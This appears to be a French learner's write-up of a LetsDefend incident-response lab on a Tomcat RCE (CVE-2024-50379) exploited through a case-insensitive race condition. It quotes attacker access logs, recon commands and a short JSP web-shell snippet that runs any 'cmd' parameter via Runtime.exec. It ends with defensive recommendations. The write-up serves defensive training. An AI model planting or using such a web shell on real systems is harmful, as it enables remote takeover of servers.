# Day 012 — SOC334 : Apache Tomcat RCE (CVE-2024-50379)

| | |
|---|---|
| Plateforme | [LetsDefend](https://letsdefend.io/) |
| Catégorie | SOC — Web Attack / Incident Response |
| Type | Web Attack — RCE |
| Sévérité | Critical |
| Difficulté | Hard |
| Rôle | Incident Responder |
| Date | 2026-08-27 |
| Verdict | **True Positive** |

Deuxième lab SOC (LetsDefend), et première **attaque web** côté analyste : un serveur Apache Tomcat exploité via une **race condition (CVE-2024-50379)** aboutissant à un **RCE**. On investigue via les access logs et l'endpoint, puis on décide TP/FP.

## Contexte

Alerte **SOC334 – Apache Tomcat RCE Exploitation Detected (CVE-2024-50379)**. L'alerte L1 indique que l'attaquant a uploadé un fichier `FILE.jsp`, mais que seul `file.jsp` a été trouvé dans le dossier uploads — escalade en L2 pour investigation approfondie.

![Détail de l'alerte SOC334](screenshots/01-alerte-soc334-detail.png)

Faits de l'alerte :

| Champ | Valeur |
|---|---|
| Hostname | `TOM-Upload01` (`172.16.20.47`, Windows Server 2019) |
| Requested URL | `172.16.20.47/upload.jsp` |
| Uploaded File | `FILE.jsp` |
| Content-Type | multipart/form-data (upload de fichier) |
| Device Action | Allowed |
| MITRE | T1190 (Exploit Public-Facing Application) |

## La vulnérabilité — CVE-2024-50379

Une **race condition TOCTOU** (Time-Of-Check to Time-Of-Use) dans Tomcat, sur un système de fichiers **insensible à la casse** (Windows). Comme `FILE.jsp` et `file.jsp` sont vus comme le même fichier, l'attaquant exploite le décalage entre la vérification et l'utilisation pour faire **compiler et exécuter** un `.jsp` (normalement interdit à l'upload). Résultat : **RCE**. Le fait que le serveur soit **Windows Server 2019** est un maillon essentiel (un Tomcat Linux, sensible à la casse, n'aurait pas été vulnérable de la même façon).

## Investigation (playbook)

Le playbook démarre par des rappels de méthode : comprendre pourquoi l'alerte s'est déclenchée (nom de la règle + direction du trafic), collecter le contexte (propriété/réputation des IP), et se connecter à la machine.

![Comprendre l'alerte](screenshots/02-playbook-comprendre-alerte.png)
![Collect Data](screenshots/03-playbook-collect-data.png)
![Connect to the Machine](screenshots/04-playbook-connect-machine.png)

### Analyse des access logs

Sur la machine connectée, on ouvre les access logs Tomcat (`localhost_access_log.2025-01-10.txt`).

![Access log de l'attaquant](screenshots/05-access-log-attaquant.png)
![Playbook - Investigate Access logs](screenshots/06-playbook-investigate-logs.png)

L'IP **`3.144.85.113`** (externe) mène l'attaque :

```
GET /fileupload.jsp   -> 404      (brute-force des endpoints d'upload)
GET /uploads.jsp      -> 404
GET /upload.jsp       -> 200 1442 (endpoint trouvé)
GET //uploads/        -> 200 4763 (dossier uploads trouvé)
GET //uploads/file.jsp-> 200      (WEB-SHELL présent)
GET /upload.jsp (x4, 13:40-13:44) -> 200  (tentatives répétées = exploitation de la race condition)
```

Une **2ᵉ IP** `95.214.55.226` accède aussi à `//uploads/file.jsp` (200) — second hôte de l'attaquant.

### Examen du contenu HTTP — le web-shell

Le playbook rappelle d'examiner tous les champs de la requête, pas seulement l'URL (le payload est dans le corps de l'upload).

![Playbook - Examine HTTP Traffic](screenshots/07-playbook-examine-http.png)

On ouvre `file.jsp` sur la machine — c'est un web-shell d'exécution de commandes :

```jsp
if (request.getParameter("cmd") != null) {
    Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
    // ... renvoie la sortie de la commande dans la page
}
```

`Runtime.getRuntime().exec(request.getParameter("cmd"))` exécute **n'importe quelle commande** passée en paramètre `?cmd=`. C'est un RCE fonctionnel.

![Contenu du web-shell file.jsp](screenshots/08-webshell-file-jsp.png)

### Type d'attaque

![Playbook - type d'attaque](screenshots/09-playbook-attack-type.png)

**Réponse attendue par LetsDefend : `Other`.** Leur justification : le vecteur distinctif est la **race condition + le contournement de casse** de Tomcat, qui ne rentre dans aucune catégorie standard → *Other*. La capacité du web-shell relève aussi de la **Command Injection** (les deux sont mentionnés dans l'explication officielle), mais la clé de correction est **Other**. À retenir : quand la faille exploite un mécanisme atypique (race condition, bug de parsing) plutôt qu'une injection classique, LetsDefend classe en *Other*.

### Est-ce un test planifié ?

On vérifie dans Email Security qu'aucun mail n'annonce un pentest sur `TOM-Upload01`.

![Playbook - test planifié ?](screenshots/10-playbook-planned-test.png)
![Email Security - aucun mail](screenshots/11-email-security-aucun-mail.png)

Recherche à vide → **Not Planned** (vraie attaque, pas un test autorisé).

### Direction du trafic

![Playbook - direction du trafic](screenshots/12-playbook-direction-trafic.png)

Attaquant externe (`3.144.85.113`, Internet) → serveur interne (`172.16.20.47`) → **Internet → Company Network** (attaque entrante).

### L'attaque a-t-elle réussi ?

![Playbook - vérifier le succès](screenshots/13-playbook-attaque-reussie.png)

Le conseil : pour une command injection, regarder le **Command History** de l'endpoint. Sur `TOM-Upload01`, onglet Terminal History :

```
2025-01-10 13:53:49  whoami.exe
2025-01-10 13:54:01  net.exe
2025-01-10 13:54:11  whoami.exe
2025-01-10 13:54:23  tasklist.exe
```

De la **reconnaissance post-exploitation** exécutée via le web-shell (~13 min après le dépôt). Le serveur est **compromis**.

![Endpoint - Command History](screenshots/14-endpoint-command-history.png)
![Playbook - attaque réussie ?](screenshots/15-playbook-was-successful.png)

→ **Yes**, l'attaque a réussi.

### Containment

Le serveur étant compromis, on l'isole via l'EDR (`Request Containment`).

![Playbook - containment](screenshots/16-playbook-containment.png)
![Endpoint - host isolé](screenshots/17-endpoint-host-contained.png)

### Lessons Learned & documentation

![Playbook - Lesson Learned](screenshots/18-playbook-lesson-learned.png)
![Playbook - Add Artifacts](screenshots/19-playbook-add-artifacts.png)

### Verdict final

![Review & Submit - True Positive](screenshots/20-playbook-review-truepositive.png)
![Case clôturé](screenshots/21-case-closed-rapport.png)
![Récapitulatif des réponses du playbook](screenshots/22-playbook-answers-summary.png)

Chaîne de preuves complète → **True Positive** (case clôturé, playbook 92 %).

## Récapitulatif

| Élément | Valeur |
|---|---|
| Verdict | **True Positive** |
| Vulnérabilité | CVE-2024-50379 (TOCTOU race condition, Tomcat/Windows) |
| Attaquant | `3.144.85.113` (+ `95.214.55.226`) |
| Serveur compromis | `172.16.20.47` (TOM-Upload01, Windows Server 2019) |
| Web-shell | `/uploads/file.jsp` (RCE via `Runtime.exec`) |
| Type d'attaque (LetsDefend) | `Other` (race condition/case bypass) ; capacité = Command Injection |
| Commandes exécutées | `whoami`, `net`, `tasklist` |
| Direction | Internet → Company Network |
| Actions | serveur isolé (EDR), IOCs documentés |

Chaîne d'attaque :

```
3.144.85.113 (Internet)  ->  brute-force endpoints d'upload
   ->  exploitation race condition sur /upload.jsp (CVE-2024-50379)
   ->  web-shell /uploads/file.jsp déposé (RCE via Runtime.exec)
   ->  commandes whoami/net/tasklist exécutées  ->  serveur COMPROMIS
```

Mapping MITRE ATT&CK : T1190 (Exploit Public-Facing App), T1505.003 (Web Shell), T1059.003 (Windows Command Shell), T1083 (File and Directory Discovery), T1057 (Process Discovery).

## Ce que je retiens

Première investigation d'attaque **web** côté SOC, et difficulté Hard. Le fil : reconstituer l'attaque à partir des **access logs** (brute-force → endpoint trouvé → web-shell déposé → requêtes répétées de la race condition), confirmer le vecteur en **lisant le code du web-shell** (`Runtime.exec`), puis **prouver le succès** via le Command History de l'endpoint (`whoami/net/tasklist`). La leçon clé, comme au Day-011 : distinguer « web-shell déposé » de « serveur réellement compromis » — ce sont les commandes exécutées qui font le True Positive. Point d'honnêteté : sur le *type d'attaque*, j'avais répondu Command Injection alors que LetsDefend attendait *Other* (la race condition/case bypass ne rentre pas dans une catégorie standard) — utile à retenir pour les failles à mécanisme atypique.

## Côté défense / recommandations

- **Patcher Tomcat** vers la version corrigeant CVE-2024-50379.
- Configurer le servlet par défaut en **`readonly=true`** (interdire les uploads via PUT).
- Interdire l'exécution de `.jsp` dans le répertoire `/uploads`, supprimer `file.jsp`.
- Déployer un **WAF** devant le serveur ; bloquer `3.144.85.113` et `95.214.55.226`.
- Réimager le serveur compromis et vérifier l'absence de persistance.
- Détection : alerter sur `java.exe` (Tomcat) lançant `cmd.exe`/`powershell.exe`, sur les uploads `.jsp`/`.war`, et sur les rafales de requêtes vers un même endpoint (signature de race condition).
